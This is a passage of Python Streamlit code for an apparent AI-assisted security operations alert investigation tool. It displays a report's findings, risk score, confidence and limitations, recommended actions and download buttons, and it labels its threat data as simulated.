            d4.markdown(f"**Target IP:** `{details.get('target_ip', 'N/A')}`")
            d5.markdown(f"**Domain:** `{details.get('domain', 'N/A')}`")
            d6.markdown(f"**Username:** `{details.get('username', 'N/A')}`")

            iocs = details.get("additional_iocs", [])
            if iocs:
                st.markdown(f"**Additional IoCs:** {', '.join(iocs)}")

            st.divider()

            # ── Section 3: Evidence Collected ───────────────────────
            st.markdown("#### 🗂️ Evidence Collected")
            evidence = report.get("evidence_collected", [])
            if evidence:
                for ev in evidence:
                    confirmed = "✅ Confirmed" if ev.get("is_confirmed") else "⚠️ Simulated"
                    source_tag = ev.get("data_source_note", "SIMULATED_DATA")
                    with st.expander(
                        f"🔧 {ev.get('tool_name', '?')} — {confirmed} [{source_tag}]",
                        expanded=False
                    ):
                        st.markdown(f"**Input:** `{ev.get('input_used', '')}`")
                        st.markdown(f"**Summary:** {ev.get('output_summary', '')}")
            else:
                st.info("No evidence items recorded.")

            st.divider()

            # ── Section 4: Investigation Steps ──────────────────────
            with st.expander("📋 Investigation Steps (Full Trace)", expanded=False):
                for s in report.get("investigation_steps", []):
                    icon = {"TOOL_CALL": "🔧", "LLM_REASONING": "🧠",
                            "DECISION": "⚖️", "REPORT": "📋"}.get(s.get("action_type", ""), "•")
                    st.markdown(f"**{icon} Step {s.get('step_number', '?')}:** {s.get('description', '')}")

            st.divider()

            # ── Section 5: Findings ──────────────────────────────────
            st.markdown("#### 🚨 Findings")
            findings_list = report.get("findings", [])
            if findings_list:
                for finding in findings_list:
                    sev = finding.get("severity", "MEDIUM")
                    confirmed = finding.get("is_confirmed", False)
                    sev_color = {
                        "CRITICAL": "🔴", "HIGH": "🟠",
                        "MEDIUM": "🟡", "LOW": "🟢", "UNKNOWN": "⚪"
                    }.get(sev, "⚪")
                    conf_label = "**[CONFIRMED]**" if confirmed else "*[SUSPECTED]*"
                    with st.expander(
                        f"{sev_color} [{sev}] {finding.get('title', 'Unnamed')} {conf_label}",
                        expanded=True
                    ):
                        st.markdown(finding.get("description", ""))
                        evidence_refs = finding.get("supporting_evidence", [])
                        if evidence_refs:
                            st.caption(f"Supporting evidence: {', '.join(evidence_refs)}")
            else:
                st.info("No findings recorded.")

            st.divider()

            # ── Section 6: Risk Assessment ───────────────────────────
            st.markdown("#### ⚠️ Risk Assessment")
            risk = report.get("risk_assessment", {})
            risk_level = risk.get("overall_risk_level", "UNKNOWN")
            risk_score = risk.get("risk_score", 0)

            ra1, ra2 = st.columns([1, 2])
            with ra1:
                risk_color = {
                    "CRITICAL": "red", "HIGH": "orange",
                    "MEDIUM": "yellow", "LOW": "green",
                    "MINIMAL": "gray"
                }.get(risk_level, "gray")
                st.markdown(
                    f"<div style='text-align:center; padding:1rem; "
                    f"background:#{'fee2e2' if risk_level=='CRITICAL' else 'fef3c7' if risk_level in ('HIGH','MEDIUM') else 'f0fdf4'}; "
                    f"border-radius:8px;'>"
                    f"<div style='font-size:2.5rem; font-weight:bold; color:#{'dc2626' if risk_level=='CRITICAL' else 'd97706' if risk_level in ('HIGH','MEDIUM') else '16a34a'};'>"
                    f"{risk_score}</div>"
                    f"<div style='font-size:0.9rem; color:#666;'>Risk Score / 100</div>"
                    f"<div style='font-size:1.1rem; font-weight:bold; margin-top:0.3rem;'>{risk_level}</div>"
                    f"</div>",
                    unsafe_allow_html=True
                )
            with ra2:
                st.markdown(f"**Attack Vector:** {risk.get('attack_vector', 'N/A')}")
                st.markdown(f"**Potential Impact:** {risk.get('potential_impact', 'N/A')}")
                assets = risk.get("affected_assets", [])
                if assets:
                    st.markdown(f"**Affected Assets:** {', '.join(assets)}")
                threat_actor = risk.get("threat_actor_assessment")
                if threat_actor:
                    st.markdown(f"**Threat Actor Assessment:** {threat_actor}")

            st.divider()

            # ── Section 7: Confidence & Limitations ─────────────────
            st.markdown("#### 🎯 Confidence & Limitations")
            conf = report.get("confidence_and_limitations", {})
            conf_level = conf.get("overall_confidence", "MEDIUM")
            conf_color = {"HIGH": "green", "MEDIUM": "orange", "LOW": "red"}.get(conf_level, "gray")
            st.markdown(
                f"**Confidence Level:** :{conf_color}[{conf_level}] — {conf.get('confidence_rationale', '')}"
            )

            lim_col, assump_col = st.columns(2)
            with lim_col:
                st.markdown("**Data Limitations:**")
                for lim in conf.get("data_limitations", ["None noted."]):
                    st.markdown(f"- {lim}")
            with assump_col:
                st.markdown("**Assumptions Made:**")
                for assump in conf.get("assumptions_made", ["None noted."]):
                    st.markdown(f"- {assump}")

            add_data = conf.get("recommended_additional_data", [])
            if add_data:
                st.markdown("**Recommended Additional Data:**")
                for d in add_data:
                    st.markdown(f"- {d}")

            st.divider()

            # ── Section 8: Recommended Actions ──────────────────────
            st.markdown("#### ✅ Recommended Actions")
            actions = report.get("recommended_actions", [])
            if actions:
                priority_order = {"IMMEDIATE": 0, "SHORT_TERM": 1, "LONG_TERM": 2}
                actions_sorted = sorted(actions, key=lambda a: priority_order.get(a.get("priority", "LONG_TERM"), 3))

                for action in actions_sorted:
                    priority = action.get("priority", "SHORT_TERM")
                    p_icon = {"IMMEDIATE": "🔴", "SHORT_TERM": "🟡", "LONG_TERM": "🟢"}.get(priority, "⚪")
                    with st.expander(
                        f"{p_icon} [{priority}] {action.get('action', '')[:80]}",
                        expanded=priority == "IMMEDIATE"
                    ):
                        st.markdown(f"**Rationale:** {action.get('rationale', '')}")
                        if action.get("responsible_team"):
                            st.markdown(f"**Responsible Team:** {action.get('responsible_team')}")
            else:
                st.info("No recommended actions generated.")

            st.divider()

            # ── Section 9: Final Analyst Summary ────────────────────
            st.markdown("#### 📝 Final Analyst Summary")
            st.success(report.get("final_analyst_summary", "No summary provided."))

            # ── Download buttons ─────────────────────────────────────
            st.divider()

            # Prepare markdown string
            final_md = result.get("final_report_markdown")
            if not final_md:
                try:
                    from models.report import InvestigationReport
                    final_md = InvestigationReport(**report).export_markdown()
                except Exception:
                    final_md = f"# AI SOC Alert Investigation Report\n\n```json\n{final_json}\n```"

            dl1, dl2 = st.columns(2)
            with dl1:
                st.download_button(
                    label="⬇️ Download Report (JSON)",
                    data=final_json,
                    file_name=f"soc_report_{report.get('report_id', 'unknown')}.json",
                    mime="application/json",
                    use_container_width=True,
                )
            with dl2:
                st.download_button(
                    label="⬇️ Download Report (Markdown)",
                    data=final_md,
                    file_name=f"soc_report_{report.get('report_id', 'unknown')}.md",
                    mime="text/markdown",
                    use_container_width=True,
                )


# ---------------------------------------------------------------------------
# Footer
# ---------------------------------------------------------------------------
st.divider()
st.markdown(
    "<div style='text-align:center; color:#718096; font-size:0.8rem;'>"
    "AI SOC Alert Investigation Agent v1.0 · Read-only analyst · "
    "All threat intelligence is simulated · Do not use in production without real data sources"
    "</div>",
    unsafe_allow_html=True,
)
